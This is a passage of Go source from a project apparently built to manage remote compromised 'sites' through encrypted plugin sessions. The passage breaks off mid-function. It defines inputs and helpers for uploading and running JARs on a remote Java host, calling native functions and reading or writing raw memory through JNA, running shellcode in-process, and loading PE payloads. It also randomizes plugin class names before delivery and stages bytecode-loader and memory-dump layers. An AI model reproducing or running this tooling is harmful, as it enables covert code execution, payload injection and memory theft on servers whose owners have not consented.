package app

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"maps"
	"strconv"
	"strings"
	"time"

	"noone/internal/assets"
	"noone/internal/comm/envelope"
	"noone/internal/comm/ntlv"
	"noone/internal/comm/session"
	"noone/internal/javaclass"
	"noone/internal/javaexec"
	"noone/internal/javainspector"
	"noone/internal/store"
)

// ==================== Input & Output DTOs ====================

type JavaJARLoadInput struct {
	Action      string               `json:"action,omitempty"` // load_disk | load_memory | assemble_begin | assemble_append | assemble_commit | assemble_abort
	Path        string               `json:"path,omitempty"`
	JarBytesB64 string               `json:"jar_bytes_b64,omitempty"`
	ArtifactID  string               `json:"artifact_id,omitempty"`
	Label       string               `json:"label,omitempty"`
	Parent      *javaexec.ParentSpec `json:"parent,omitempty"`
	UploadID    string               `json:"upload_id,omitempty"`
	TotalBytes  int                  `json:"total_bytes,omitempty"`
	SHA256      string               `json:"sha256,omitempty"`
	ChunkB64    string               `json:"chunk_b64,omitempty"`
	TimeoutMS   uint32               `json:"timeout_ms,omitempty"`
}

type JavaJARInspectInput struct {
	Action           string `json:"action,omitempty"` // list_jars | list_classes | describe
	JarID            string `json:"jar_id,omitempty"`
	Offset           int    `json:"offset,omitempty"`
	Limit            int    `json:"limit,omitempty"`
	Query            string `json:"query,omitempty"`
	IncludeResources bool   `json:"include_resources,omitempty"`
	ClassName        string `json:"class_name,omitempty"`
	ResourceName     string `json:"resource_name,omitempty"`
}

type JavaJARInvokeInput struct {
	Action     string   `json:"action,omitempty"` // invoke | run_main
	JarID      string   `json:"jar_id"`
	ClassName  string   `json:"class_name,omitempty"`
	Method     string   `json:"method,omitempty"`
	Args       string   `json:"args,omitempty"`
	InvokeArgs []string `json:"invoke_args,omitempty"`
	TimeoutMS  uint32   `json:"timeout_ms,omitempty"`
}

type JavaJARUnloadInput struct {
	JarID string `json:"jar_id"`
	Force bool   `json:"force,omitempty"`
}

type JavaJNARuntimeInput struct {
	Action      string         `json:"action,omitempty"` // status | install | uninstall | bridge_has | bridge_describe | bridge_acquire | bridge_invoke | bridge_release | bridge_status
	StagingPath string         `json:"staging_path,omitempty"`
	Force       bool           `json:"force,omitempty"`
	ToolID      string         `json:"tool_id,omitempty"`
	ConsumerID  string         `json:"consumer_id,omitempty"`
	LeaseID     string         `json:"lease_id,omitempty"`
	ToolAction  string         `json:"tool_action,omitempty"`
	CallArgs    map[string]any `json:"call_args,omitempty"`
}

type JavaJNAArgSpec struct {
	Type  string `json:"type"`
	Value any    `json:"value"`
}

type JavaJNANativeInput struct {
	Action           string           `json:"action"` // load_library | get_function | invoke | alloc | alloc_string | read_memory | write_memory | read_string | write_string | free | release_library | list_handles
	Library          string           `json:"library,omitempty"`
	LibID            string           `json:"lib_id,omitempty"`
	Symbol           string           `json:"symbol,omitempty"`
	CallFlags        int              `json:"call_flags,omitempty"`
	FnID             string           `json:"fn_id,omitempty"`
	ReturnType       string           `json:"return_type,omitempty"`
	ReturnLength     int              `json:"return_length,omitempty"`
	NativeArgs       []JavaJNAArgSpec `json:"args,omitempty"`
	CaptureLastError bool             `json:"capture_last_error,omitempty"`
	Size             int64            `json:"size,omitempty"`
	Wide             bool             `json:"wide,omitempty"`
	Value            string           `json:"value,omitempty"`
	HandleID         string           `json:"handle_id,omitempty"`
	MemID            string           `json:"mem_id,omitempty"`
	StrID            string           `json:"str_id,omitempty"`
	Address          string           `json:"address,omitempty"`
	Offset           int64            `json:"offset,omitempty"`
	Length           int              `json:"length,omitempty"`
	DataB64          string           `json:"data_b64,omitempty"`
	Hex              string           `json:"hex,omitempty"`
}

type JavaNativeProbeInput struct {
	StagingPath  string `json:"staging_path,omitempty"`
	VerifyHelper bool   `json:"verify_helper,omitempty"`
}

type JavaNativeShellcodeInput struct {
	PayloadB64       string `json:"payload_b64,omitempty"`
	PayloadHex       string `json:"payload_hex,omitempty"`
	PayloadPath      string `json:"payload_path,omitempty"`
	DeclaredOS       string `json:"declared_os"`
	DeclaredArch     string `json:"declared_arch"`
	DeclaredBits     string `json:"declared_bits"`
	EntryOffset      int    `json:"entry_offset,omitempty"`
	ArgText          string `json:"arg_text,omitempty"`
	ExecutionMode    string `json:"execution_mode,omitempty"` // helper | in_process
	ConfirmInProcess bool   `json:"confirm_in_process,omitempty"`
	StagingPath      string `json:"staging_path,omitempty"`
	TimeoutMS        uint32 `json:"timeout_ms,omitempty"`
}

type JavaNativePEInput struct {
	PayloadB64  string `json:"payload_b64,omitempty"`
	PayloadHex  string `json:"payload_hex,omitempty"`
	PayloadPath string `json:"payload_path,omitempty"`
	ExportName  string `json:"export_name,omitempty"`
	ArgText     string `json:"arg_text,omitempty"`
	StagingPath string `json:"staging_path,omitempty"`
	TimeoutMS   uint32 `json:"timeout_ms,omitempty"`
}

// ==================== Host & Layer Staging Helpers ====================

func (s *Service) resolveCodeExecLayerPayload(site *store.Site, keys envelope.DerivedKeys, layerID string) ([]byte, error) {
	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	if cur := s.pluginClients[site.ID]; cur != nil && cur.keyHash == kh && cur.ep == site.Endpoint {
		if cached, ok := cur.javaPayloads[layerID]; ok && cached.variantID == "java5-universal" && len(cached.payload) > 0 {
			out := append([]byte(nil), cached.payload...)
			s.mu.Unlock()
			return out, nil
		}
	}
	s.mu.Unlock()

	raw, err := assets.ResolveCodeExecLayer(layerID)
	if err != nil {
		return nil, err
	}
	renamed, _, err := javaclass.RandomizeClassName(raw, "Plugin")
	if err != nil {
		return nil, fmt.Errorf("randomize code exec layer %s: %w", layerID, err)
	}
	s.mu.Lock()
	cur := s.ensureCachedPluginClientLocked(site, kh)
	cur.javaPayloads[layerID] = cachedPluginPayload{
		variantID: "java5-universal",
		payload:   append([]byte(nil), renamed...),
	}
	s.mu.Unlock()
	return renamed, nil
}

func (s *Service) ensureCachedPluginClientLocked(site *store.Site, kh string) *cachedPluginClient {
	cur := s.pluginClients[site.ID]
	if cur == nil || cur.keyHash != kh || cur.ep != site.Endpoint {
		if cur != nil {
			closeAndClearPendingJarUploadsLocked(cur)
		}
		cur = &cachedPluginClient{
			keyHash:           kh,
			ep:                site.Endpoint,
			javaPayloads:      make(map[string]cachedPluginPayload),
			stagedHostLayers:  make(map[string]string),
			loadedJarBytes:    make(map[string][]byte),
			loadedJarSHA:      make(map[string]string),
			loadedJarDiskPath: make(map[string]string),
			pendingJarUploads: make(map[string]*pendingJarUploadSession),
		}
		s.pluginClients[site.ID] = cur
	}
	if cur.javaPayloads == nil {
		cur.javaPayloads = make(map[string]cachedPluginPayload)
	}
	if cur.stagedHostLayers == nil {
		cur.stagedHostLayers = make(map[string]string)
	}
	if cur.loadedJarBytes == nil {
		cur.loadedJarBytes = make(map[string][]byte)
	}
	if cur.loadedJarSHA == nil {
		cur.loadedJarSHA = make(map[string]string)
	}
	if cur.loadedJarDiskPath == nil {
		cur.loadedJarDiskPath = make(map[string]string)
	}
	if cur.pendingJarUploads == nil {
		cur.pendingJarUploads = make(map[string]*pendingJarUploadSession)
	}
	return cur
}

func prunePendingJarUploadsLocked(cur *cachedPluginClient, now time.Time) {
	if cur == nil || len(cur.pendingJarUploads) == 0 {
		return
	}
	for uid, sess := range cur.pendingJarUploads {
		if sess == nil || sess.closed || !now.Before(sess.expiresAt) {
			if sess != nil {
				sess.closed = true
			}
			delete(cur.pendingJarUploads, uid)
		}
	}
}

func closeAndClearPendingJarUploadsLocked(cur *cachedPluginClient) {
	if cur == nil || len(cur.pendingJarUploads) == 0 {
		return
	}
	for _, sess := range cur.pendingJarUploads {
		if sess != nil {
			sess.closed = true
		}
	}
	clear(cur.pendingJarUploads)
}

func (s *Service) pruneSitePendingJarUploads(siteID string, now time.Time) {
	if siteID == "" {
		return
	}
	s.mu.Lock()
	if cur := s.pluginClients[siteID]; cur != nil {
		prunePendingJarUploadsLocked(cur, now)
	}
	s.mu.Unlock()
}

func allowedRootsFromScope(authScope *store.ActivityAuthScope) []string {
	if authScope == nil || len(authScope.AllowedRoots) == 0 {
		return nil
	}
	return authScope.AllowedRoots
}

func applyAllowedRootsArg(args map[string]any, allowedRoots []string) {
	if len(allowedRoots) > 0 && args != nil {
		args["allowed_roots"] = []byte(strings.Join(allowedRoots, "\n"))
	}
}

func decisionForJavaExecCode(errCode string) string {
	if errCode == "path_not_allowed" {
		return "deny"
	}
	return "allow"
}

func decodeJARUploadChunk(chunkB64 string) ([]byte, error) {
	var b strings.Builder
	b.Grow(len(chunkB64))
	for i := 0; i < len(chunkB64); i++ {
		switch chunkB64[i] {
		case ' ', '\t', '\r', '\n':
		default:
			b.WriteByte(chunkB64[i])
		}
	}
	clean := b.String()
	if clean == "" {
		return nil, &javaexec.Error{Code: "invalid_input", Message: "chunk_b64 must not be empty"}
	}
	raw, err := base64.StdEncoding.DecodeString(clean)
	if err != nil {
		return nil, &javaexec.Error{Code: "invalid_input", Message: "invalid base64 chunk_b64: " + err.Error()}
	}
	if len(raw) == 0 {
		return nil, &javaexec.Error{Code: "invalid_input", Message: "decoded chunk_b64 is empty"}
	}
	if len(raw) > javaexec.JARChunkBytes {
		return nil, &javaexec.Error{
			Code:    "payload_too_large",
			Message: fmt.Sprintf("chunk size %d exceeds limit of %d bytes", len(raw), javaexec.JARChunkBytes),
		}
	}
	return raw, nil
}

func isValidOptionalSHA256Hex(raw string) bool {
	trimmed := strings.TrimSpace(raw)
	if trimmed == "" {
		return true
	}
	if len(trimmed) != 64 {
		return false
	}
	_, err := hex.DecodeString(trimmed)
	return err == nil
}

func (s *Service) invokeJavaExecHost(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	args map[string]any,
	timeoutMS uint32,
) (*session.PluginExecResponse, error) {
	hostPayload, err := s.resolveCodeExecLayerPayload(site, keys, assets.PluginIDJavaCodeExecHost)
	if err != nil {
		return nil, err
	}
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultBytecodeTimeoutMS
	}
	resp, err := pc.InvokePlugin(ctx, session.PluginExecRequest{
		PluginID:  assets.PluginIDJavaCodeExecHost,
		PluginVer: "1.0.0",
		Payload:   hostPayload,
		Args:      args,
		TimeoutMS: timeoutMS,
	})
	if err != nil {
		return nil, err
	}
	if hid := strings.TrimSpace(ntlv.ScalarString(resp.Data["host_id"])); hid != "" {
		kh := hex.EncodeToString(keys.Magic[:])
		s.mu.Lock()
		cur := s.ensureCachedPluginClientLocked(site, kh)
		if cur.codeExecHostID != "" && cur.codeExecHostID != hid {
			clear(cur.stagedHostLayers)
			clear(cur.loadedJarBytes)
			clear(cur.loadedJarSHA)
			clear(cur.loadedJarDiskPath)
			closeAndClearPendingJarUploadsLocked(cur)
		}
		cur.codeExecHostID = hid
		s.mu.Unlock()
	}
	return resp, nil
}

func (s *Service) invokeJavaExecHostLayer(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	layerID, layerVer string,
	layerArgs map[string]any,
	timeoutMS uint32,
) (*session.PluginExecResponse, error) {
	var layerPayload []byte
	var err error
	switch {
	case layerID == assets.PluginIDBytecodeLoader:
		layerPayload, _, _, _, err = s.resolveBuiltinPluginArtifact(ctx, site, keys, pc, assets.PluginIDBytecodeLoader)
	case layerID == assets.PluginIDMemoryDump:
		layerPayload, _, _, _, err = s.resolveBuiltinPluginArtifact(ctx, site, keys, pc, assets.PluginIDMemoryDump)
	case javainspector.IsInternalPluginID(layerID):
		layerPayload, _, err = s.resolveJavaInspectorLayerPayload(site, keys, layerID)
	default:
		layerPayload, err = s.resolveCodeExecLayerPayload(site, keys, layerID)
	}
	if err != nil {
		return nil, err
	}
	layerSHA := javaexec.SHA256Hex(layerPayload)
	layerSHABytes, _ := hex.DecodeString(layerSHA)

	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	var alreadyStaged bool
	if cur := s.pluginClients[site.ID]; cur != nil && cur.keyHash == kh && cur.ep == site.Endpoint && cur.codeExecHostID != "" {
		alreadyStaged = cur.stagedHostLayers[layerID] == layerSHA
	}
	s.mu.Unlock()

	callArgs := map[string]any{
		"action":     []byte("layer_exec"),
		"layer_id":   []byte(layerID),
		"layer_ver":  []byte(layerVer),
		"layer_args": layerArgs,
	}
	if !alreadyStaged {
		callArgs["layer_payload"] = layerPayload
		callArgs["layer_sha256"] = layerSHABytes
	}
	resp, err := s.invokeJavaExecHost(ctx, site, keys, pc, callArgs, timeoutMS)
	if err != nil {
		return nil, err
	}
	if ntlv.ScalarString(resp.Data["error_code"]) == "layer_not_staged" && alreadyStaged {
		callArgs["layer_payload"] = layerPayload
		callArgs["layer_sha256"] = layerSHABytes
		resp, err = s.invokeJavaExecHost(ctx, site, keys, pc, callArgs, timeoutMS)
		if err != nil {
			return nil, err
		}
	}
	errCode := strings.TrimSpace(ntlv.ScalarString(resp.Data["error_code"]))
	if resp.OK &&
		errCode != "layer_not_staged" &&
		errCode != "payload_too_large" &&
		errCode != "digest_mismatch" &&
		errCode != "abi_mismatch" {
		s.mu.Lock()
		cur := s.ensureCachedPluginClientLocked(site, kh)
		cur.stagedHostLayers[layerID] = layerSHA
		s.mu.Unlock()
	}
	return resp, nil
}

func (s *Service) notifyJavaExecConsumerUnloaded(ctx context.Context, site *store.Site, keys envelope.DerivedKeys, pc session.EndpointSession, consumerID string) {
	if site == nil || consumerID == "" || consumerID == "*" {
		return
	}
	_, _ = s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
		"action":     []byte("tools_bridge"),
		"sub_action": []byte("consumer_unloaded"),
		"sub_args": map[string]any{
			"consumer_id": []byte(consumerID),
		},
	}, 5000)
}

func (s *Service) uploadChunkedToHost(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	purpose string,
	data []byte,
	timeoutMS uint32,
) (string, error) {
	sha := javaexec.SHA256Hex(data)
	beginResp, err := s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
		"action":      []byte("assemble_begin"),
		"purpose":     []byte(purpose),
		"total_bytes": []byte(strconv.Itoa(len(data))),
		"sha256":      []byte(sha),
	}, max(timeoutMS, 15000))
	if err != nil {
		return "", err
	}
	bm := ntlvStringMap(beginResp.Data)
	if !beginResp.OK || bm["ok"] == "0" {
		return "", &javaexec.Error{Code: firstNonEmpty(bm["error_code"], "upload_failed"), Message: firstNonEmpty(bm["error_message"], "assemble_begin failed")}
	}
	uploadID := bm["upload_id"]
	if uploadID == "" {
		return "", &javaexec.Error{Code: "upload_failed", Message: "missing upload_id from host assemble_begin"}
	}
	for off := 0; off < len(data); off += javaexec.JARChunkBytes {
		end := min(off+javaexec.JARChunkBytes, len(data))
		chunkResp, cerr := s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
			"action":    []byte("assemble_append"),
			"upload_id": []byte(uploadID),
			"chunk":     data[off:end],
		}, max(timeoutMS, 15000))
		if cerr != nil {
			s.abortHostUpload(ctx, site, keys, pc, uploadID)
			return "", cerr
		}
		cm := ntlvStringMap(chunkResp.Data)
		if !chunkResp.OK || cm["ok"] == "0" {
			s.abortHostUpload(ctx, site, keys, pc, uploadID)
			return "", &javaexec.Error{Code: firstNonEmpty(cm["error_code"], "upload_failed"), Message: firstNonEmpty(cm["error_message"], "assemble_append failed")}
		}
	}
	return uploadID, nil
}

func (s *Service) abortHostUpload(ctx context.Context, site *store.Site, keys envelope.DerivedKeys, pc session.EndpointSession, uploadID string) {
	if uploadID == "" {
		return
	}
	_, _ = s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
		"action":    []byte("assemble_abort"),
		"upload_id": []byte(uploadID),
	}, 5000)
}

func (s *Service) buildInMemoryJARFromArtifact(siteID, artifactID string) ([]byte, string, error) {
	art, ok := s.lookupJavaExecArtifact(siteID, artifactID)
	if !ok {
		return nil, "", &javaexec.Error{Code: "not_found", Message: "compiled artifact not found or expired: " + artifactID}
	}
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	manifest := "Manifest-Version: 1.0\r\nCreated-By: NoOne ECJ Snippet Compiler\r\n"
	if art.PrimaryClassName != "" {
		manifest += "Main-Class: " + art.PrimaryClassName + "\r\n"
	}
	mw, err := zw.Create("META-INF/MANIFEST.MF")
	if err != nil {
		return nil, "", err
	}
	if _, err := mw.Write([]byte(manifest)); err != nil {
		return nil, "", err
	}
	for _, cls := range art.Classes {
		raw, err := base64.StdEncoding.DecodeString(cls.ClassBytesB64)
		if err != nil {
			return nil, "", err
		}
		entry := strings.ReplaceAll(cls.ClassName, ".", "/") + ".class"
		cw, err := zw.Create(entry)
		if err != nil {
			return nil, "", err
		}
		if _, err := cw.Write(raw); err != nil {
			return nil, "", err
		}
	}
	if err := zw.Close(); err != nil {
		return nil, "", err
	}
	label := art.PrimaryClassName
	if idx := strings.LastIndexByte(label, '.'); idx >= 0 {
		label = label[idx+1:]
	}
	if label == "" {
		label = "snippet"
	}
	return buf.Bytes(), label + ".jar", nil
}

func (s *Service) lookupLoadedJarBytes(siteID, jarID string) ([]byte, string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if cur := s.pluginClients[siteID]; cur != nil {
		if b := cur.loadedJarBytes[jarID]; len(b) > 0 {
			return append([]byte(nil), b...), cur.loadedJarSHA[jarID]
		}
	}
	return nil, ""
}

func (s *Service) lookupLoadedJarSHA(siteID, jarID string) string {
	s.mu.Lock()
	defer s.mu.Unlock()
	if cur := s.pluginClients[siteID]; cur != nil {
		return cur.loadedJarSHA[jarID]
	}
	return ""
}

const memoryJarSentinelPath = ":memory:"

func (s *Service) rememberLoadedJarMeta(site *store.Site, keys envelope.DerivedKeys, jarID, sha, diskPath string) {
	if jarID == "" || sha == "" {
		return
	}
	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	cur := s.ensureCachedPluginClientLocked(site, kh)
	cur.loadedJarSHA[jarID] = strings.ToLower(strings.TrimSpace(sha))
	if diskPath != "" {
		cur.loadedJarDiskPath[jarID] = diskPath
	}
	s.mu.Unlock()
}

func (s *Service) rememberLoadedJarBytes(site *store.Site, keys envelope.DerivedKeys, jarID string, raw []byte, sha string) {
	s.rememberLoadedJarBytesWithSource(site, keys, jarID, raw, sha, "")
}

func (s *Service) rememberLoadedJarBytesWithSource(site *store.Site, keys envelope.DerivedKeys, jarID string, raw []byte, sha, sourcePath string) {
	if jarID == "" || len(raw) == 0 || len(raw) > javaexec.MaxJARMemoryBytes {
		return
	}
	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	cur := s.ensureCachedPluginClientLocked(site, kh)
	cur.loadedJarBytes[jarID] = append([]byte(nil), raw...)
	if sha == "" {
		sha = javaexec.SHA256Hex(raw)
	}
	cur.loadedJarSHA[jarID] = strings.ToLower(strings.TrimSpace(sha))
	if sourcePath != "" {
		cur.loadedJarDiskPath[jarID] = sourcePath
	}
	s.mu.Unlock()
}

func (s *Service) forgetLoadedJarBytes(siteID, jarID string) {
	s.mu.Lock()
	if cur := s.pluginClients[siteID]; cur != nil {
		delete(cur.loadedJarBytes, jarID)
		delete(cur.loadedJarSHA, jarID)
		delete(cur.loadedJarDiskPath, jarID)
	}
	s.mu.Unlock()
}

func (s *Service) checkCachedDiskJarAllowedRoots(siteID, jarID string, allowedRoots []string) error {
	if len(allowedRoots) == 0 || siteID == "" || jarID == "" {
		return nil
	}
	s.mu.Lock()
	var diskPath string
	if cur := s.pluginClients[siteID]; cur != nil {
		diskPath = cur.loadedJarDiskPath[jarID]
	}
	s.mu.Unlock()
	if diskPath == "" || diskPath == memoryJarSentinelPath {
		return nil
	}
	return javaexec.CheckAllowedRoots(diskPath, allowedRoots)
}

func (s *Service) isKnownAllowedJarHandle(siteID, jarID string, allowedRoots []string) bool {
	if len(allowedRoots) == 0 {
		return true
	}
	s.mu.Lock()
	var diskPath string
	if cur := s.pluginClients[siteID]; cur != nil {
		diskPath = cur.loadedJarDiskPath[jarID]
	}
	s.mu.Unlock()
	if diskPath == "" {
		return false
	}
	if diskPath == memoryJarSentinelPath {
		return true
	}
	return javaexec.CheckAllowedRoots(diskPath, allowedRoots) == nil
}

func (s *Service) lookupParentJarSHAFromHost(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	jarID string,
	allowedRoots []string,
) (string, error) {
	trimmed := strings.TrimSpace(jarID)
	if trimmed == "" {
		return "", &javaexec.Error{Code: "invalid_argument", Message: "parent.jar_id is required"}
	}
	layerArgs := map[string]any{"action": []byte("list_jars")}
	applyAllowedRootsArg(layerArgs, allowedRoots)
	resp, err := s.invokeJavaExecHostLayer(ctx, site, keys, pc, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, 15000)
	if err != nil {
		return "", err
	}
	m := ntlvStringMap(resp.Data)
	if !resp.OK || m["ok"] == "0" {
		return "", &javaexec.Error{
			Code:    firstNonEmpty(resp.ErrorCode, m["error_code"], "jar_inspect_failed"),
			Message: firstNonEmpty(resp.ErrorMessage, m["error_message"], "failed to inspect loaded JAR handles"),
		}
	}
	rawList, _ := resp.Data["jars"].([]any)
	for _, item := range rawList {
		entry, ok := item.(map[string]any)
		if !ok {
			continue
		}
		if strings.TrimSpace(ntlv.ScalarString(entry["jar_id"])) != trimmed {
			continue
		}
		mode := strings.ToLower(strings.TrimSpace(ntlv.ScalarString(entry["mode"])))
		jarPath := strings.TrimSpace(ntlv.ScalarString(entry["path"]))
		sha := strings.ToLower(strings.TrimSpace(ntlv.ScalarString(entry["sha256"])))
		sourceMarker := memoryJarSentinelPath
		if mode == "disk" {
			sourceMarker = jarPath
			if len(allowedRoots) > 0 {
				if cerr := javaexec.CheckAllowedRoots(jarPath, allowedRoots); cerr != nil {
					return "", cerr
				}
			}
		}
		if sha != "" {
			s.rememberLoadedJarMeta(site, keys, trimmed, sha, sourceMarker)
		}
		return sha, nil
	}
	return "", &javaexec.Error{Code: "handle_not_found", Message: "JAR handle not found on host: " + trimmed}
}

func (s *Service) resolveParentJarSHAForSite(ctx context.Context, siteID, jarID string, allowedRoots []string) (string, error) {
	call, err := s.newRemotePluginClient(ctx, siteID, s.pingTimeout)
	if err != nil {
		return "", err
	}
	defer call.cancel()
	return s.lookupParentJarSHAFromHost(call.ctx, call.site, call.keys, call.sess, jarID, allowedRoots)
}

func (s *Service) fetchOrLookupLoadedJarForCompile(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	jarID string,
	allowedRoots []string,
) ([]byte, string, error) {
	trimmed := strings.TrimSpace(jarID)
	if trimmed == "" {
		return nil, "", nil
	}
	if err := s.checkCachedDiskJarAllowedRoots(site.ID, trimmed, allowedRoots); err != nil {
		return nil, "", err
	}
	if len(allowedRoots) > 0 && !s.isKnownAllowedJarHandle(site.ID, trimmed, allowedRoots) {
		if _, err := s.lookupParentJarSHAFromHost(ctx, site, keys, pc, trimmed, allowedRoots); err != nil {
			return nil, "", err
		}
	}
	if raw, sha := s.lookupLoadedJarBytes(site.ID, trimmed); len(raw) > 0 {
		return raw, sha, nil
	}
	expectedCachedSHA := strings.ToLower(strings.TrimSpace(s.lookupLoadedJarSHA(site.ID, trimmed)))
	var assembled bytes.Buffer
	offset := 0
	var sha string
	for {
		layerArgs := map[string]any{
			"action":    []byte("export_classpath_jar"),
			"jar_id":    []byte(trimmed),
			"offset":    []byte(strconv.Itoa(offset)),
			"max_bytes": []byte(strconv.Itoa(javaexec.JARChunkBytes)),
		}
		applyAllowedRootsArg(layerArgs, allowedRoots)
		resp, err := s.invokeJavaExecHostLayer(ctx, site, keys, pc, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, 20000)
		if err != nil {
			return nil, "", err
		}
		m := ntlvStringMap(resp.Data)
		if !resp.OK || m["ok"] == "0" {
			return nil, "", &javaexec.Error{
				Code:    firstNonEmpty(resp.ErrorCode, m["error_code"], "handle_not_found"),
				Message: firstNonEmpty(resp.ErrorMessage, m["error_message"], "failed to export JAR classpath"),
			}
		}
		if sVal := strings.TrimSpace(m["sha256"]); sVal != "" {
			sha = strings.ToLower(sVal)
		}
		chunk, _ := resp.Data["chunk"].([]byte)
		if len(chunk) > 0 {
			if assembled.Len()+len(chunk) > javaexec.MaxJARMemoryBytes {
				return nil, "", &javaexec.Error{Code: "payload_too_large", Message: "exported JAR exceeds 16 MiB local ECJ classpath limit"}
			}
			assembled.Write(chunk)
			offset += len(chunk)
		}
		if m["eof"] == "1" || len(chunk) == 0 {
			break
		}
	}
	out := assembled.Bytes()
	actualSHA := javaexec.SHA256Hex(out)
	if sha != "" && actualSHA != sha {
		return nil, "", &javaexec.Error{
			Code:    "jar_digest_mismatch",
			Message: fmt.Sprintf("exported JAR sha256 mismatch (expected %s, got %s)", sha, actualSHA),
		}
	}
	if expectedCachedSHA != "" && actualSHA != expectedCachedSHA {
		return nil, "", &javaexec.Error{
			Code:    "jar_digest_mismatch",
			Message: fmt.Sprintf("exported JAR sha256 mismatch against loaded handle (expected %s, got %s)", expectedCachedSHA, actualSHA),
		}
	}
	if sha == "" {
		sha = actualSHA
	}
	if len(out) > 0 {
		s.rememberLoadedJarBytes(site, keys, trimmed, out, sha)
	}
	return out, sha, nil
}

func (s *Service) resolveLoadedJarForCompile(ctx context.Context, siteID, jarID string, allowedRoots []string) ([]byte, string, error) {
	trimmed := strings.TrimSpace(jarID)
	if trimmed == "" {
		return nil, "", nil
	}
	if err := s.checkCachedDiskJarAllowedRoots(siteID, trimmed, allowedRoots); err != nil {
		return nil, "", err
	}
	if len(allowedRoots) == 0 {
		if raw, sha := s.lookupLoadedJarBytes(siteID, trimmed); len(raw) > 0 {
			return raw, sha, nil
		}
	} else if s.isKnownAllowedJarHandle(siteID, trimmed, allowedRoots) {
		if raw, sha := s.lookupLoadedJarBytes(siteID, trimmed); len(raw) > 0 {
			return raw, sha, nil
		}
	}
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		return nil, "", err
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		return nil, "", err
	}
	defer call.cancel()
	return s.fetchOrLookupLoadedJarForCompile(call.ctx, call.site, call.keys, call.sess, trimmed, allowedRoots)
}

func (s *Service) probeTargetPlatformForCodeExec(ctx context.Context, site *store.Site, keys envelope.DerivedKeys, pc session.EndpointSession, stagingPath string, allowedRoots []string) (map[string]string, error) {
	args := map[string]any{"action": []byte("probe")}
	if strings.TrimSpace(stagingPath) != "" {
		args["staging_path"] = []byte(strings.TrimSpace(stagingPath))
	}
	applyAllowedRootsArg(args, allowedRoots)
	resp, err := s.invokeJavaExecHost(ctx, site, keys, pc, args, 10000)
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	if !resp.OK || m["ok"] == "0" {
		errCode := firstNonEmpty(resp.ErrorCode, m["error_code"], "probe_failed")
		errMsg := firstNonEmpty(resp.ErrorMessage, m["error_message"], "target probe failed")
		return nil, &javaexec.Error{Code: errCode, Message: errMsg}
	}
	if len(allowedRoots) > 0 {
		remoteStaging := strings.TrimSpace(m["staging_dir"])
		if remoteStaging == "" {
			return nil, &javaexec.Error{Code: "path_not_allowed", Message: "path outside allowed_roots: no staging directory within allowed_roots"}
		}
		if cerr := javaexec.CheckAllowedRoots(remoteStaging, allowedRoots); cerr != nil {
			return nil, cerr
		}
	}
	return m, nil
}

// ==================== Phase 2: java.jar Service Methods ====================

func (s *Service) LoadJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARLoadInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		switch {
		case strings.TrimSpace(in.Path) != "":
			action = "load_disk"
		case strings.TrimSpace(in.UploadID) != "" && strings.TrimSpace(in.ChunkB64) != "":
			action = "assemble_append"
		default:
			action = "load_memory"
		}
	}
	source := "java_exec"
	actName := "java.code_exec.jar_load"
	if actor.Type == "mcp" {
		source = "load_java_jar"
		actName = "mcp.load_java_jar"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	if _, err := s.requireJavaSite(ctx, siteID); err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.Path, "deny", errorCodeOf(err), &store.ActivityDetails{
			Summary:   "JAR load rejected",
			Params:    map[string]any{"action": action, "path": in.Path},
			AuthScope: authScope,
			Result:    errorResultDetails(err),
			HighRisk:  true,
		})
		return nil, err
	}
	trace := newPluginRunTrace()
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = 30000
	}
	if timeoutMS > javaexec.MaxExecTimeoutMS {
		timeoutMS = javaexec.MaxExecTimeoutMS
	}

	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.Path, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR load denied", Params: map[string]any{"action": action, "path": in.Path}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	allowedRoots := allowedRootsFromScope(authScope)

	if action == "assemble_begin" || action == "assemble_append" || action == "assemble_abort" {
		kh := hex.EncodeToString(keys.Magic[:])
		reqMeta := map[string]any{"action": action, "upload_id": strings.TrimSpace(in.UploadID), "total_bytes": in.TotalBytes}
		logUploadFail := func(target string, opErr error) {
			s.logActivityWithDetails(ctx, actor, actName, site.ID, target, "allow", errorCodeOf(opErr), &store.ActivityDetails{
				Summary:   "JAR upload " + action + " failed",
				Params:    reqMeta,
				AuthScope: authScope,
				Result:    errorResultDetails(opErr),
				HighRisk:  true,
			})
